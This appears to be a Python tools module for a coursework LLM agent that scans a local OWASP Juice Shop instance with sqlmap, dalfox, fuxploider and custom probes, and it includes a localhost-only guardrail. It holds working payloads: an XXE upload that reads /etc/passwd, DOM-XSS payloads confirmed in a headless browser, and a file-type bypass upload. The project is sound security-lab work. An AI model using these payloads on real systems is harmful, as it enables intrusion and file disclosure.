"""
tools.py
--------
The scanning tools the agent can call. Each function is a thin, SAFE wrapper
around a real security scanner:

    run_sqlmap     -> SQL injection      (sqlmap)
    run_dalfox     -> Cross-site scripting (dalfox)
    run_fuxploider -> unrestricted file upload (fuxploider)
    recon          -> list candidate Juice Shop endpoints to reason about

Design notes
------------
* Every wrapper returns a small JSON-able dict SUMMARY (tool, endpoint, whether
  a vuln was found, a short evidence string, and the path to the full raw log).
  The summary is what goes back to the LLM so it can decide the next move; the
  full output is written to output/raw/ for the report/demo.
* Subprocess is always called with an argument LIST (never shell=True with
  string interpolation), so a weird endpoint value can't inject shell commands.
* Everything is scoped to the local TARGET_URL. There is a guardrail that
  refuses to scan anything that isn't clearly localhost, because the assignment
  (and the law) only permits scanning your OWN local instance.
"""

import os
import re
import json
import uuid
import shutil
import subprocess
import urllib.parse
import requests
from datetime import datetime, timezone

RAW_DIR = os.path.join(os.path.dirname(__file__), "output", "raw")
os.makedirs(RAW_DIR, exist_ok=True)


# --------------------------------------------------------------------------
# Safety guardrail: only ever touch the local instance
# --------------------------------------------------------------------------
def _assert_local(url: str):
    """Refuse to scan anything that isn't localhost / 127.0.0.1 / a private IP."""
    host = (urllib.parse.urlparse(url).hostname or "").lower()
    allowed_exact = {"localhost", "127.0.0.1", "0.0.0.0", "::1", "host.docker.internal"}
    is_private = (
        host.startswith("10.")
        or host.startswith("192.168.")
        or re.match(r"^172\.(1[6-9]|2[0-9]|3[0-1])\.", host) is not None
    )
    if host not in allowed_exact and not is_private:
        raise PermissionError(
            f"Refusing to scan non-local host {host!r}. "
            "This agent may only target your own local Juice Shop instance."
        )


def _ts() -> str:
    return datetime.now(timezone.utc).strftime("%Y%m%d_%H%M%S")


def _save_raw(prefix: str, content: str) -> str:
    path = os.path.join(RAW_DIR, f"{prefix}_{_ts()}.txt")
    with open(path, "w", encoding="utf-8", errors="replace") as f:
        f.write(content)
    # return a repo-relative path so logs/findings are portable
    return os.path.relpath(path, os.path.dirname(__file__))


def _run(cmd: list, timeout: int, cwd: str = None) -> tuple:
    """Run a command, capturing stdout+stderr. Returns (combined_output, note).
    cwd: directory to run from (fuxploider opens data files by relative path)."""
    exe = cmd[0]
    if shutil.which(exe) is None and not os.path.exists(exe):
        return "", f"TOOL_NOT_INSTALLED: '{exe}' is not on PATH. See README install steps."
    try:
        proc = subprocess.run(
            cmd,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
            timeout=timeout,
            cwd=cwd,
        )
        return proc.stdout, f"exit_code={proc.returncode}"
    except subprocess.TimeoutExpired as e:
        partial = e.output or ""
        if isinstance(partial, bytes):
            partial = partial.decode("utf-8", "replace")
        return partial, f"TIMEOUT after {timeout}s (partial output saved)"


def _timeout() -> int:
    return int(os.getenv("TOOL_TIMEOUT", "300"))


# --------------------------------------------------------------------------
# recon: give the agent something to reason about
# --------------------------------------------------------------------------
def recon(target_url: str) -> dict:
    """
    Return a list of Juice Shop endpoints that are common targets for each
    vulnerability class. This is seed knowledge, NOT a scan - the agent decides
    which of these (if any) to actually test, and in what order.
    """
    _assert_local(target_url)
    base = target_url.rstrip("/")
    # Each endpoint carries an EXACT recommended tool call. A small model should
    # copy "recommended" verbatim instead of inventing args (passing a POST body
    # to a GET endpoint, cranking --level=5, etc. all produce false negatives).
    endpoints = [
        {"url": f"{base}/rest/products/search?q=test", "classes": ["sqli"],
         "note": "Product search. GET param 'q' is the most reliable SQLi in Juice Shop.",
         "recommended": {"tool": "run_sqlmap",
                         "args": {"target_url": f"{base}/rest/products/search?q=test",
                                  "extra_args": "--level=2 --risk=2"}},
         "warn": "GET endpoint: do NOT pass 'data'. Never use --level above 3."},
        {"url": f"{base}/rest/user/login", "classes": ["sqli"],
         "note": "Login email field; classic auth-bypass SQLi. Returns 401 on failed login.",
         "recommended": {"tool": "run_sqlmap",
                         "args": {"target_url": f"{base}/rest/user/login",
                                  "data": '{"email":"test","password":"test"}',
                                  "extra_args": "--level=2 --risk=2"}}},
        {"url": f"{base}/rest/products/search?q=test", "classes": ["xss"],
         "note": "Search 'q'. Juice Shop XSS is DOM-based (Angular renders it), so "
                 "dalfox (HTTP-only) usually finds nothing - if it does, escalate to "
                 "run_xss_probe, which confirms execution in a headless browser.",
         "recommended": {"tool": "run_dalfox",
                         "args": {"target_url": f"{base}/rest/products/search?q=test"}},
         "escalate_if_nothing": {"tool": "run_xss_probe",
                                 "args": {"target_url": base}}},
        {"url": f"{base}/api/Feedbacks", "classes": ["xss"],
         "note": "Feedback comment field; stored XSS candidate.",
         "recommended": {"tool": "run_dalfox",
                         "args": {"target_url": f"{base}/api/Feedbacks"}}},
        {"url": f"{base}/file-upload", "classes": ["file_upload"],
         "note": "Juice Shop's real upload sink (unauthenticated). fuxploider scrapes "
                 "HTML forms and can't read this REST endpoint, so if fuxploider finds "
                 "nothing, escalate to run_upload_probe on the SAME url.",
         "recommended": {"tool": "run_fuxploider",
                         "args": {"target_url": f"{base}/file-upload"}},
         "escalate_if_nothing": {"tool": "run_upload_probe",
                                 "args": {"target_url": f"{base}/file-upload"}}},
    ]
    return {
        "tool": "recon",
        "target": base,
        "endpoints": endpoints,
        "hint": "For each vuln class, call the endpoint's 'recommended' tool with its "
                "'args' as given. If a scan returns vulnerable=false AND that endpoint has "
                "an 'escalate_if_nothing' tool, run THAT next on the same target - this is "
                "the agentic escalation step. Cover all three classes (sqli, xss, file_upload). "
                "A class with no vulnerable result is a valid outcome - note it and move on. "
                "Do NOT record a finding unless a scan actually returned vulnerable=true.",
    }


# --------------------------------------------------------------------------
# sqlmap: SQL injection
# --------------------------------------------------------------------------
def run_sqlmap(target_url: str, data: str = None, extra_args: str = None) -> dict:
    """
    Run sqlmap against one URL.
    data       : optional POST body, e.g. '{"email":"a","password":"b"}' or 'a=1&b=2'
    extra_args : optional extra sqlmap flags, e.g. '--level=2 --risk=2'
    """
    _assert_local(target_url)
    cmd = [
        "sqlmap", "-u", target_url,
        "--batch",             # never prompt; fully automated
        "--flush-session",     # fresh run each time (reproducible for the demo)
        "--disable-coloring",
        "--ignore-code=401",   # Juice Shop returns 401 on failed login; keep testing anyway
    ]
    # Guard: if the URL already carries a query string (a GET endpoint like
    # ?q=test), ignore any POST 'data' the model tried to attach - sending a body
    # flips sqlmap to POST and makes it miss the GET injection (a false negative).
    if data and "?" in target_url:
        data = None
    if data:
        cmd += ["--data", data]
    if extra_args:
        # Cap aggressiveness so a stray --level=5 --risk=3 can't DoS Juice Shop.
        safe = []
        for tok in extra_args.split():
            if tok.startswith("--level="):
                tok = "--level=" + min(int(tok.split("=")[1] or 1), 3).__str__()
            elif tok.startswith("--risk="):
                tok = "--risk=" + min(int(tok.split("=")[1] or 1), 2).__str__()
            safe.append(tok)
        cmd += safe

    out, note = _run(cmd, _timeout())
    raw_path = _save_raw("sqlmap", f"CMD: {' '.join(cmd)}\nNOTE: {note}\n\n{out}")

    # crude but reliable signal parsing
    lowered = out.lower()
    vulnerable = ("is vulnerable" in lowered) or ("sqlmap identified the following injection" in lowered)
    params = re.findall(r"Parameter: ([^\s(]+)", out)
    dbms = None
    m = re.search(r"back-end DBMS: (.+)", out)
    if m:
        dbms = m.group(1).strip()

    return {
        "tool": "sqlmap",
        "vuln_class": "sqli",
        "endpoint": target_url,
        "vulnerable": bool(vulnerable),
        "parameters": params,
        "dbms": dbms,
        "evidence": _snippet(out, ["is vulnerable", "injection point", "Parameter:"]),
        "run_note": note,
        "raw_output": raw_path,
    }


# --------------------------------------------------------------------------
# dalfox: XSS
# --------------------------------------------------------------------------
def run_dalfox(target_url: str, data: str = None, extra_args: str = None) -> dict:
    """
    Run dalfox against one URL (GET) or with POST data.
    """
    _assert_local(target_url)
    mode = "url"
    cmd = ["dalfox", mode, target_url, "--no-color", "--silence"]
    if data:
        cmd += ["--data", data]
    if extra_args:
        cmd += extra_args.split()

    out, note = _run(cmd, _timeout())
    raw_path = _save_raw("dalfox", f"CMD: {' '.join(cmd)}\nNOTE: {note}\n\n{out}")

    lowered = out.lower()
    vulnerable = ("[poc]" in lowered) or ("triggered xss" in lowered) or ("[v]" in lowered)

    return {
        "tool": "dalfox",
        "vuln_class": "xss",
        "endpoint": target_url,
        "vulnerable": bool(vulnerable),
        "evidence": _snippet(out, ["[POC]", "[V]", "triggered", "GET "]),
        "run_note": note,
        "raw_output": raw_path,
    }


# --------------------------------------------------------------------------
# fuxploider: unrestricted file upload
# --------------------------------------------------------------------------
def run_fuxploider(target_url: str, extra_args: str = None) -> dict:
    """
    Run fuxploider against a file-upload endpoint.
    fuxploider is a cloned python tool, so we call it as: python3 fuxploider.py
    (configurable via FUXPLOIDER_CMD env var).
    """
    _assert_local(target_url)
    fux = os.getenv("FUXPLOIDER_CMD")
    base_args = ["--url", target_url, "--not-regex", "wrong"]
    work_dir = None  # fuxploider loads templates.json by relative path -> run from its folder
    if fux:
        parts = fux.split()
        cmd = parts + base_args
        # if the command points at a .py file, run from that file's directory
        script = next((p for p in parts if p.endswith(".py")), None)
        if script and os.path.exists(script):
            work_dir = os.path.dirname(os.path.abspath(script))
    elif shutil.which("fuxploider"):
        cmd = ["fuxploider"] + base_args
    else:
        # Auto-find a cloned fuxploider.py in the usual spots (no .env needed).
        candidates = [
            os.path.join(os.path.dirname(__file__), "fuxploider", "fuxploider.py"),
            os.path.expanduser("~/fuxploider/fuxploider.py"),
            os.path.expanduser("~/Desktop/fuxploider/fuxploider.py"),
        ]
        script = next((p for p in candidates if os.path.exists(p)), candidates[0])
        # -W ignore silences Py3.12 SyntaxWarnings from fuxploider's old regexes
        cmd = ["python3", "-W", "ignore", script] + base_args
        work_dir = os.path.dirname(os.path.abspath(script))
    if extra_args:
        cmd += extra_args.split()

    out, note = _run(cmd, _timeout(), cwd=work_dir)
    raw_path = _save_raw("fuxploider", f"CMD: {' '.join(cmd)}\nNOTE: {note}\n\n{out}")

    lowered = out.lower()
    found = re.findall(r"found a valid payload.*|uploaded.*\.(php|html|svg|js)", lowered)
    vulnerable = bool(found) or ("valid extension" in lowered)

    return {
        "tool": "fuxploider",
        "vuln_class": "file_upload",
        "endpoint": target_url,
        "vulnerable": bool(vulnerable),
        "evidence": _snippet(out, ["valid", "uploaded", "payload", "extension"]),
        "run_note": note,
        "raw_output": raw_path,
    }


# --------------------------------------------------------------------------
# upload_probe: direct file-upload check (Juice Shop /file-upload is a REST
# endpoint with no HTML form, so fuxploider can't scrape it - this probe POSTs
# multipart uploads straight at the endpoint and reads the server's response).
# --------------------------------------------------------------------------
def run_upload_probe(target_url: str, extra_args: str = None) -> dict:
    """
    Test a file-upload endpoint directly over HTTP for:
      1) type-restriction bypass  (does a disallowed type get accepted?)
      2) XXE via XML upload        (does the server parse entities / leak files?)
    Point target_url at Juice Shop's real upload sink, e.g.
      http://localhost:3000/file-upload
    """
    _assert_local(target_url)
    results, findings = [], []

    # 1) disallowed file type (Juice Shop should only allow PDF/ZIP server-side)
    try:
        files = {"file": ("exploit.html", b"<html>probe</html>", "text/html")}
        r = requests.post(target_url, files=files, timeout=30)
        body = (r.text or "")[:300]
        blocked = ("forbidden file type" in body.lower()
                   or r.status_code in (400, 403, 415, 500))
        results.append(f"[type-bypass] .html upload -> HTTP {r.status_code} | {body[:120]!r}")
        if not blocked and r.status_code < 300:
            findings.append({
                "vuln_class": "file_upload", "tool": "upload_probe", "subtype": "type-bypass",
                "endpoint": target_url, "parameter": "file", "confidence": "confirmed",
                "evidence": f"Server accepted a disallowed .html file (HTTP {r.status_code}); "
                            f"the PDF/ZIP restriction is enforced only client-side.",
            })
    except requests.RequestException as e:
        results.append(f"[type-bypass] request error: {e}")

    # 2) XXE via XML upload (reads a local file inside YOUR OWN container).
    try:
        xxe = ('<?xml version="1.0" encoding="UTF-8"?>'
               '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
               '<foo>&xxe;</foo>')
        files = {"file": ("probe.xml", xxe.encode(), "application/xml")}
        r = requests.post(target_url, files=files, timeout=30)
        body = r.text or ""
        leaked = "root:" in body
        results.append(f"[xxe-xml] upload -> HTTP {r.status_code} | /etc/passwd reflected={leaked}")
        if leaked:
            snippet = body[body.find("root:"): body.find("root:") + 60].replace("\n", " ")
            findings.append({
                "vuln_class": "file_upload", "tool": "upload_probe", "subtype": "xxe",
                "endpoint": target_url, "parameter": "file", "confidence": "confirmed",
                "evidence": f"XXE in XML upload handler: /etc/passwd disclosed in response "
                            f"(\"{snippet}...\").",
            })
    except requests.RequestException as e:
        results.append(f"[xxe-xml] request error: {e}")

    out = "\n".join(results)
    raw_path = _save_raw("upload_probe", f"TARGET: {target_url}\n\n{out}")
    for f in findings:
        f["raw_output"] = raw_path
    return {
        "tool": "upload_probe",
        "vuln_class": "file_upload",
        "endpoint": target_url,
        "vulnerable": len(findings) > 0,
        "findings": findings,
        "evidence": (f"{len(findings)} upload issue(s) confirmed"
                     if findings else (out[:400] or "(no response)")),
        "run_note": "ok",
        "raw_output": raw_path,
    }


# --------------------------------------------------------------------------
# xss_probe: headless-browser XSS check. Juice Shop's XSS is DOM-based (Angular
# renders the payload client-side), so an HTTP-only tool like dalfox can't see
# it. This drives a real headless Chromium, loads the SPA search route with a
# payload, and confirms execution by catching the JS dialog it fires.
# --------------------------------------------------------------------------
# Known-working Juice Shop DOM-XSS payloads for the search-result sink. The
# <script> payload does NOT work (Angular strips it) - these do, because the
# sink renders them via innerHTML and the javascript:/onerror handler fires.
# The agent does NOT get to choose the payload (it tends to pick <script>);
# the probe always uses these proven ones.
_XSS_PAYLOADS = [
    '<iframe src="javascript:alert(`xss-probe-fired`)">',
    '<img src=x onerror="alert(`xss-probe-fired`)">',
]


def run_xss_probe(target_url: str, payload: str = None) -> dict:
    """
    Confirm DOM-based XSS by loading the Juice Shop search route in a headless
    browser and detecting whether a built-in payload executes (fires a dialog).
    target_url: the app base, e.g. http://localhost:3000 (path/hash are ignored).
    `payload` is accepted for API compatibility but IGNORED - the probe uses its
    own proven payloads, because a <script> tag (what a model tends to pass) is
    sanitized by Angular and never fires.
    Requires Playwright:  pip install playwright && playwright install chromium
    """
    _assert_local(target_url)

    try:
        from playwright.sync_api import sync_playwright
    except ImportError:
        return {
            "tool": "xss_probe", "vuln_class": "xss", "endpoint": target_url,
            "vulnerable": False,
            "evidence": "PLAYWRIGHT_NOT_INSTALLED: run 'pip install playwright' then "
                        "'playwright install chromium'. See README.",
            "run_note": "dependency_missing", "raw_output": None,
        }

    pr = urllib.parse.urlparse(target_url)
    base = f"{pr.scheme}://{pr.netloc}"
    # Distinct Juice Shop DOM-XSS sinks to confirm, each its own finding.
    routes = [
        ("search", "/#/search?q=", "DOM XSS via product search 'q' parameter"),
        ("track-order", "/#/track-result?id=", "Reflected XSS via order-tracking 'id' parameter"),
    ]
    log_lines, findings = [], []

    try:
        with sync_playwright() as p:
            browser = p.chromium.launch(headless=True)
            page = browser.new_page()
            fired = {"flag": False, "msg": ""}

            def on_dialog(d):
                fired["flag"] = True
                fired["msg"] = d.message
                try:
                    d.dismiss()
                except Exception:
                    pass
            page.on("dialog", on_dialog)

            for subtype, route, desc in routes:
                hit_url = ""
                for pl in _XSS_PAYLOADS:
                    fired["flag"] = False
                    test_url = f"{base}{route}{urllib.parse.quote(pl)}"
                    hit_url = test_url
                    log_lines.append(f"--- [{subtype}] payload: {pl}")
                    try:
                        page.goto(test_url, wait_until="networkidle", timeout=30000)
                        page.wait_for_timeout(2000)
                    except Exception as e:
                        log_lines.append(f"    [nav error] {e}")
                    if fired["flag"]:
                        log_lines.append(f"    [DIALOG FIRED] {fired['msg']!r}")
                        break
                if fired["flag"]:
                    findings.append({
                        "vuln_class": "xss", "tool": "xss_probe", "subtype": subtype,
                        "endpoint": hit_url, "parameter": "q" if subtype == "search" else "id",
                        "confidence": "confirmed",
                        "evidence": f"{desc}: JS dialog fired ({fired['msg']!r}) in headless browser.",
                        "raw_output": None,
                    })
            browser.close()
    except Exception as e:
        log_lines.append(f"[ERROR] {e}")

    raw_path = _save_raw("xss_probe", "\n".join(log_lines))
    for f in findings:
        f["raw_output"] = raw_path
    vulnerable = len(findings) > 0
    return {
        "tool": "xss_probe", "vuln_class": "xss", "endpoint": base,
        "vulnerable": vulnerable,
        "findings": findings,
        "evidence": (f"{len(findings)} XSS sink(s) confirmed via headless browser"
                     if vulnerable else "No payload executed on tested routes."),
        "run_note": "ok", "raw_output": raw_path,
    }


# --------------------------------------------------------------------------
# helpers
# --------------------------------------------------------------------------
def _snippet(text: str, keywords, max_lines: int = 6) -> str:
    """Pull the most relevant lines out of a big tool dump for the LLM."""
    if not text:
        return "(no output)"
    hits = [ln.strip() for ln in text.splitlines()
            if any(k.lower() in ln.lower() for k in keywords)]
    if not hits:
        hits = [ln.strip() for ln in text.splitlines() if ln.strip()][-max_lines:]
    return "\n".join(hits[:max_lines])[:1200]
